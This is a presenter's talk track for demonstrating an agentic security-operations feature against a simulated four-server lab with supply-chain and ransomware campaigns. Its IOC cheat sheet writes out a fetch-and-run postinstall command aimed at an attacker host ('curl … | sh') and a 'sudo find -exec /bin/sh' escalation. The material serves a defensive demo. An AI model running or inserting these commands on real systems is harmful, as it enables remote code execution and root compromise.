# Demo talk track — AlertZero (Agentic SOC) for customers

**Duration:** 35-45 min of demo and 10-15 min of Q&A · **Version:** Elastic 9.6 (technical preview) · **Environment:** 4 "ACME" Linux servers with Elastic Defend.

> Proposal titles are written by the LLM and change on every run. This talk track uses the examples from the rehearsal (23 Nov). Look them up by **category and host**, not by exact title.

---

## Short version: 20 minutes (the recommended one)

Ten acts are too many for most meetings. This version covers the essentials and leaves the rest as **modules** that you pull out if there is interest or time (the full acts are further down).

**Preparation:** `scripts/panel.sh` opens the panel. Press **P** for presenter mode; T-60 «Prepare demo from scratch»; T-20 «Pre-flight check» (it must come back GO or GO with warnings).

| Min | What | Full act |
|---|---|---|
| 0-2 | **The wall of alerts.** Alerts, 24 h, no filters. «Which ones are real? Which ones belong together?» | 1 |
| 2-3 | **Live:** in the panel, *Choose an attack scenario* section, turn on **Run AlertZero automatically** and launch one (e.g. *Web App Command Injection*). Say it out loud: «While we talk, an attacker is breaking into the web portal; we'll come back to it at the end». | — |
| 3-5 | **AlertZero.** Proposed actions: Respond / Configure / Investigate / Closed. Decisions, not alerts. | 2 |
| 5-9 | **False positives closed on their own**, with their reasoning (Open chat) and the same rule NOT closed when it is the attacker. | 3 |
| 9-15 | **Attack reconstructed and response.** Attack Discovery for the ransomware campaign → Respond → *Isolate host* → Open chat → **you approve** → Endpoints: isolated. | 5 |
| 15-17 | **Autonomy is a dial**, Worker by Worker. | 8 |
| 17-19 | **Back to the live attack.** In the panel, the *Detections on <host>* box (*Activity* panel, bottom right) already shows the rules that fired and the Triage verdict; show it in Alerts / Attack Discovery. | — |
| 19-20 | **Closing** and next step (workshop with their data). | Closing |

**Optional modules** (5 min each): Rule Tuning with backtest (act 4) · the *inconclusive* case on dev-ws01 (act 6) · Escalations (act 7) · Hunt and coverage (act 9) · cost and models (act 10).

### Live scenarios: which one to use for which audience

Each scenario takes less than a minute and triggers a different family of alerts. The alerts take ~5 min to show up (rule cycle); with **live mode** the panel also launches Triage and Attack Discovery after 6 min, so you have it classified within 10-15 min. Launch it early and pick it up at the end.

| Scenario (panel) | Host | Use it when… | What it shows |
|---|---|---|---|
| **Web App Command Injection** | web-prod01 | General audience, exposed web apps. **The best one for the short version.** | Many alerts from one rule + Defend behavior alerts → a single attack (web entry, download, reverse shell) |
| **PostgreSQL Turned Into a Shell** | db-prod01 | Banks, retail, anyone with critical databases | The parent is the production database; Defend flags it as RCE from a database server |
| **Covering Tracks** | web-prod01 | Forensics / IR teams, audit | 7 evasion techniques that look like maintenance on their own and like an attacker together |
| **Five Ways to Come Back** | dev-ws01 | They want to see correlation | 6-7 different rules that AlertZero joins by host, time and binary |
| **Privilege Escalation Backdoors** | ci-build01 | Technical Linux audience | UID change to 0 seen by Defend + setcap/SUID rules |
| **Secrets Hunt on the CI Server** | ci-build01 | DevSecOps, supply chain | Few alerts but critical ones: key hunting + exfiltration |
| **SSH Tunnels to the Attacker** | dev-ws01 | Networking / segmentation / OT | Reverse tunnel, port-forward to the production DB and SOCKS + code theft |

Tips:
- Launch **only one** live. Several at once fill Attack Discovery with stories and dilute the message.
- The panel is in English and Elastic-styled: it can be shared. Before that, turn off **Presenter mode** (switch top right or key P), which shows the *talking points* and the lab operations. The console with the script output is hidden by default (*Show console*).
- If the customer is very technical, show the *Detections on <host>* box: they can watch the rules and the Triage verdict arrive in real time.
- When you finish, *Clean up* on the scenario card (or *Clean up victims* in Lab operations, which also cleans the campaigns).

---

## 0. Before you start (T-20 min)

**Tabs open, in this order:**
1. Security → **Alerts** (last 24 h, no filters)
2. **AlertZero** → Proposed actions
3. AlertZero → **Watches**
4. AlertZero → **Escalations** (with the escalation already created)
5. Security → Manage → **Endpoints**, to show the isolation
6. **Workflows**, with the managed workflows visible
7. Stack Management → **Feature Settings** → AlertZero

**Checks:**
- In Respond there is at least one "Isolate host …", and it is **not yet approved**.
- In Configure there is a tuning exception and some "Enable/Create detection rule".
- `scripts/demo_check.sh` (or Pre-flight in the panel) gives GO. If it warns that campaign A has no response, act 6 goes with its plan B.
- The **dev-ws01** (npm) investigation is in Investigate, pending.
  - **Trick:** approve "Run deep forensics" on it right at the start of act 2. Forensics takes 5-10 min and the result arrives in time for act 6.
- Browser zoom at 110-125 % and light mode.

**Avoid:**
- Approving things ahead of time.
- Opening the "Analyst recommendation" entries that list many held-back `mv` commands. They mix in configuration manager noise; if they show up, see the tough questions section.

---

## 1. Key messages (what the customer has to take away)

1. **From the alert queue to decisions.** AlertZero doesn't give you more alerts, it gives you **proposed actions** with the investigation already done.
2. **Human-on-the-loop and glass box.** Every decision comes with its evidence, the exact queries and the reasoning, and **autonomy is a dial** that you decide, Watch by Watch.
3. **Native to the platform.** Same data, same EDR (Elastic Defend), same rules, workflows and your choice of models. No SIEM + SOAR + AI "glued together".

---

## 2. The story you are going to tell (fictional customer context)

**ACME** has 4 Linux servers protected by Elastic Defend:

| Host | What it is |
|---|---|
| `dev-ws01` | A developer's laptop (`mgarcia`), *payments-portal* project |
| `ci-build01` | Continuous integration server (`jenkins`) |
| `web-prod01` | Public web server (nginx) |
| `db-prod01` | PostgreSQL database with the financial backups |

In the last few hours **three things have happened at once** (the customer doesn't know yet):

- **Campaign 1 — supply chain.**
  1. `mgarcia` installs a trojanized npm package (`@acme-ui/date-pickr`).
  2. A RAT gets in, steals AWS, npm, GitHub and SSH credentials and opens reverse shells.
  3. With the stolen SSH key it jumps to the CI server and creates a backdoor account.
- **Campaign 2 — ransomware.**
  1. SSH brute force against the web server and access as `deploy`.
  2. Escalation to root through a misconfigured sudo.
  3. It wipes the history, flushes the firewall and stops auditd.
  4. It jumps to the database with the backup key and exfiltrates the financial data.
  5. **It encrypts the backups** (`.zlck` and ransom note).
- **Noise.** IT's configuration manager (`acme-cfgmgmt`) rewrites sudoers, cron and authorized_keys files every 5 min on all 4 servers. It is legitimate, but it triggers the same rules as the attacker.

---

## 3. Talk track by act

### Act 1 — The wall of alerts (3 min)

**Do:** Security → Alerts, last 24 h, remove the filters and show the histogram and the table.

**Say:**
> "This is the view you know: hundreds of alerts on just four servers. Which ones belong together? Which ones are real? Look at these: *Sudoers File Activity*, *Cron Job Created or Modified*… They come from the attacker **and** from your own IT team, with the same rule."
>
> "The industry has tried to solve this in two ways. One: buy a SIEM and then a separate SOAR so the data is actually useful, and you end up maintaining fragile integrations that break in the middle of an incident. Two: black-box AI that groups alerts without showing you the prompt, the logic, or letting you choose the model. In both cases the analyst still jumps from console to console to rebuild the context."

**Fact for the customer:** ~250 alerts and more than 40 different rules on 4 hosts, in under an hour.

---

### Act 2 — Welcome to AlertZero (2 min)

**Do:** open AlertZero → Proposed actions and show the **Respond / Configure / Investigate / Closed** sections.
*(Now, without saying anything: approve "Run deep forensics" on the dev-ws01 investigation.)*

**Say:**
> "What if I swap that view for this one? A swarm of specialized agents, the **Watches**, works in the background and hands me **decisions**, not alerts: what to respond to, what to tune, what is already resolved. The alerts are still there, but the work of triage, correlation and context gathering is already done."

Introduce the Watches in one sentence each:
- **Triage Watch**: classifies every alert (TP or FP) and closes the noise.
- **Attack Discovery**: joins alerts into attack stories.
- **Forensics Watch**: analyzes the endpoint and proposes the response.
- **Detection Watch**: rule tuning and coverage.
- **Hunt Watch**: proactive hunting based on threat reports.

---

### Act 3 — False positives closed on their own (5 min)

**Do:**
1. Open **Closed**. You will see several "**Close N alerts on … as false positive**". In the rehearsal we got "Close 16 alerts … *Sudoers File Activity*" and "Close 14 alerts … *Cron Job Created or Modified*".
2. Open one and click **Open chat**.

**Say:**
> "Triage Watch has reviewed every alert. These 16 come from IT's configuration manager: the same binary, from cron, every 5 minutes, on all 4 servers and with the header *Managed by acme-cfgmgmt*. It closed them as false positives, and only because its confidence was above the **threshold we set ourselves (0.85)**."
>
> "And here is the key: the chat has **all the reasoning**. What evidence it looked at, what queries it ran and why it decided. There is no need to trust it blindly."

**Wrap up the TP/FP idea:**
> "The same rule, *Cron Job Created or Modified*, also fired for the attacker: the RAT added its persistence to `mgarcia`'s crontab. **Those it did not close.** It doesn't filter by rule, it understands the context."

---

### Act 4 — Detection Watch: tune the rule, don't just close alerts (4 min)

**Do:** open **Configure** → "**Exclude Acme config tool writes in sudoers.d on four known hosts**", or the equivalent tuning proposal.

**Say, reading from the card:**
> "Closing the noise every day is not the solution, and Detection Watch knows it. It saw that **32 of 44 *Sudoers File Activity* alerts (73 %)** this week were false positives and proposes a **specific, narrow exception**: only `mktemp`/`mv` on `/etc/sudoers.d/*acme-*`, only those users and only these 4 hosts."
>
> "And before proposing it, it ran a **backtest**: with the current rule, 24 alerts in that window; with the exception, **0**. If I approve it, it is added to the rule's exception list and can be removed in one click."

**Message:** applying a change to detection **always** requires human approval. Rule Tuning is in *Assisted*.

---

### Act 5 — True positives: from attack to response (8 min) ⭐

**Do:**
1. In **Closed** (or Investigate) find the correlated attack. In the rehearsal we got "**Deploy Pivot Targets Finance Backups**", with 19 alerts.
2. Show it: *"SSH access to web-prod01 led to key theft, a database pivot, finance upload, and matching payload execution."*
3. Go to **Respond** → "**Isolate host web-prod01**".

**Say:**
> "Triage marked these alerts as true positives and handed them to **Attack Discovery**, which has joined them into a single story: SSH access to the web server, key theft, a jump to the database, upload of the financial data and execution of the encryptor."
>
> "Because it is part of an attack, **Forensics Watch** kicks in. It goes to the endpoint with Elastic Defend, collects the evidence and proposes the response."

**Read the justification on the card, which is very specific:**
> *"web-prod01 ran `kworkerd` as root at 10:10 and encrypted the web files to `.zlck`. The `@reboot` cron entry, the `sysupd` account with UID 0 and deploy's NOPASSWD sudo rule remain. Isolation cuts the `ext-host:8080` download channel and the SSH path to db-prod01."*

**Do:** **Open chat**, walk through the analysis and show a query (ES|QL). Then **approve the isolation**.

> "This is *human-on-the-loop*: the agent has done 95 % of the work and I make the decision with consequences. Approved."

**Do:** go to **Endpoints**. `web-prod01` shows up as **Isolated** (it takes a few seconds). If you want, show it from the host details too.

**If they ask about `sysupd`:**
> "The attacker created a second user with UID 0. That is why you see root processes attributed to `sysupd`: it is part of the attack, and Forensics has detected it as persistence."

---

### Act 6 — When the agent isn't sure: the human decides (3 min)

**Do:** go back to the **dev-ws01** investigation, "*Package Setup Executes Remote Script*", which you approved in act 2.

**Say:**
> "This case is interesting. Attack Discovery classified it as **inconclusive**: a package install script downloaded and executed something remote, and then Python was copied to a hidden path. Legitimate install or supply chain? The agent **doesn't make it up**, it asks me."
>
> "At the start of the demo I told it *'investigate in depth'*. Now Forensics has already found the RAT, `~/.cache/.node-gyp/nodeupd`, its triple persistence (cron, systemd and .bashrc) and the credential theft…"

Show whatever came out: a new proposal in Respond for dev-ws01, or the investigation chat.
**Plan B:** if there is no result yet, open the investigation chat and show the reasoning behind the "inconclusive".

---

### Act 7 — Collaboration: escalations (3 min)

**Do:** AlertZero → **Escalations** and open the escalation you created ("Demo-Escalation – npm Supply-Chain to RAT").

**Say:**
> "Want to bring in my team? I open an escalation, assign people and link the investigations. In the chat we can work **with or without the agent**, and ask it for things like an executive summary for management or an impact dashboard."

Ask something live like: *"Summarize the impact of this campaign for the CISO in 5 lines"* or *"Build me a dashboard with the affected hosts and the timeline"*.

---

### Act 8 — Autonomy is a dial (3 min)

**Do:** **Watches** → Forensics Watch → **Endpoint Analysis**, and show the autonomy (**Manual** vs **Supervised**).

**Say:**
> "Nervous about an agent isolating a host? Here you decide **per Worker** how much autonomy it has. In this demo Forensics is in **Manual**: it proposes and waits. Triage is in **Supervised**: it closes false positives on its own, but only above 0.85 confidence. Rule Tuning can only *propose*, and applying always requires a person."

Also show the **schedule** (Triage every 15 min, Attack Discovery every hour) and that each Worker runs with **its own service account and least privilege** (`alertzero_alert_triage`, etc.).

---

### Act 9 — Proactive: Hunt Watch and detection gaps (5 min)

**Do:** in **Respond**, open "**Isolate host db-prod01**" or "**Isolate host ci-build01**".

**Say:**
> "This doesn't come from an alert, it comes from **Hunt Watch**. AlertZero ingests threat reports from **Elastic Security Labs, CISA, CERT-EU, CERT-FR and the UK's NCSC**; today there are 66 reports. It turns them into hunts and runs them against our telemetry. Here it confirmed *'SSH Authorized Keys (T1098.004)'* on db-prod01: the attacker planted keys in `authorized_keys`."

**Do:** go to **Configure** → "**Enable detection rule**" or "**Create detection rule**".

**Say:**
> "And **Detection Watch** closes the loop. It read a recent report, *'56 AWS API calls in 141 milliseconds: Inside an AI-run intrusion'*: an AI-automated attacker that validates stolen credentials, pulls secrets from Secrets Manager and reads EC2 user data. It checked our coverage and proposes **enabling rules we already have that are turned off**: *AWS Secrets Manager Rapid Secrets Retrieval*, *AWS EC2 Bulk User Data Enumeration* and *AWS STS GetCallerIdentity Bulk Account Enumeration*."
>
> "Notice how it ties into our story: the RAT stole **AWS credentials** from the developer's laptop. The next thing the attacker would do is exactly this."

---

### Act 10 — Cost, models and transparency (3 min)

**Do:**
1. **Workflows** → open the managed workflow "**Alert Triage**" (or "Attack Discovery").
2. Show the steps: most are **deterministic** (queries, grouping, deduplication, thresholds) and only a few call the LLM.
3. **Feature Settings** → AlertZero: model tiers (**Efficient / Balanced / Frontier**).

**Say:**
> "Worried about the token bill? The Watches use AI only where it adds value: the rest are deterministic, auditable steps. Every Worker is a workflow you can read."
>
> "Want to switch models because it's expensive or because the provider is down? You change it here: Claude, GPT, Gemini or your own model. No model is proprietary to Elastic or mandatory."

*(This environment has no AlertZero cost dashboard. If they ask for it, show it in Elastic's reference environment or explain it with the tiers.)*

---

### Closing (2 min)

> "To recap: from about 250 alerts we have gone down to **a handful of decisions**. Around 60 were already closed as noise, with their reasoning. There are two attacks reconstructed from start to finish, a response approved by a person, a rule tuned with a backtest and detection gaps closed based on threat intelligence. **All native, transparent and with the autonomy you decide.**"

**Next step to propose:** a workshop with their use cases, their data and their noisiest rules. Ask what their daily alert volume and their MTTR are today.

---

## 4. Tough questions

| Question | Answer |
|---|---|
| "Is it production-ready?" | It is a **technical preview** in 9.6. We are showing it so you can evaluate it early and help steer the roadmap with your feedback. |
| "What if the agent gets it wrong and isolates a critical server?" | That is why the dial exists. Endpoint Analysis in **Manual** doesn't isolate anything without approval. Defend isolation is reverted in one click (*Release*), and everything is audited. |
| "Where does my data go? Do you train models on it?" | You choose the connector: Elastic Inference Service, your own Azure OpenAI or Bedrock, or a local model. There is configurable field anonymization. |
| "How do I know it doesn't hallucinate?" | Every conclusion cites the alert IDs and the ES\|QL queries that were run, and the confidence threshold is configurable. If it isn't sure, it marks it as *inconclusive* and asks (act 6). |
| "Does it replace my SOAR?" | The Watches **are** native Elastic workflows. You can read them, duplicate them and extend them with your own steps (ticketing, Slack, etc.). |
| "Linux only?" | No. Elastic Defend covers Windows, macOS and Linux, and Triage and Attack Discovery work with alerts from any source: cloud, identity, network, third parties. |
| "That 'Analyst recommendation' lists many `mv`…" | The Hunt found persistence patterns (cron, authorized_keys) that the configuration manager also touches. That is why it doesn't propose an automatic action and asks for human review: a good example of caution. |
| "How much does it cost?" | Refer them to the commercial conversation. Technically, you control cost with the model per tier, Triage's hourly budget (`budgetPerHour`) and the frequency of the Watches. |

---

## 5. Plan B

| Problem | What to do |
|---|---|
| Respond is empty | Run `scripts/06_run_workers_now.sh discovery` and wait 5-10 min. Meanwhile, show the investigation chat. |
| No FPs in Closed | Count the noise from Alerts (filter `process.executable: *acme-cfgmgmt*`) and run `scripts/06_run_workers_now.sh triage`. |
| The LLM is slow in the chat | Keep an already loaded chat open in another tab beforehand. |
| Kibana errors on a proposal | Reload the page. If it persists, show the same information in the investigation or the chat. |
| Something odd in general | `scripts/status.sh` gives a diagnosis in 5 seconds. |

---

## 6. Cheat sheet (IOCs and lab data)

| Item | Value |
|---|---|
| Attacker IP (C2 / SSH) | the one for `ext-host` (every Mac has its own: `multipass info az-attacker`), ports 8080 (C2) and 4444 (reverse shell) |
| Trojanized package | `@acme-ui/date-pickr@4.2.1` → postinstall `curl http://ext-host:8080/p/s.sh \| sh` |
| RAT | `~/.cache/.node-gyp/nodeupd` (copy of python3) + `.nodeupd.py` |
| RAT persistence | `mgarcia`'s crontab, `~/.config/systemd/user/node-gyp-update.service`, `.bashrc` |
| CI backdoor | user `svc-ci-cache` (sudo group) and key `attacker@ext` in `/root/.ssh/authorized_keys` |
| Initial access to the web server | SSH brute force and `deploy` login (weak password) |
| Escalation | `sudo find … -exec /bin/sh` (sudoers `/etc/sudoers.d/90-deploy-maint`) |
| Encryptor | `/dev/shm/kworkerd` + `.k.py`, extension `.zlck`, note `README_RESTORE_FILES.txt` |
| Persistence on the web server | root `@reboot` cron and user `sysupd` with UID 0 |
| Affected data | `/srv/backups` (db-prod01) and `/var/www/html/app` (web-prod01) |
| Legitimate noise | `/opt/acme-it/cfgmgmt/bin/acme-cfgmgmt` (cron every 5 min) |

Everything is **simulated**: there is no real malware, the C2 is a local server and the credentials are fake.
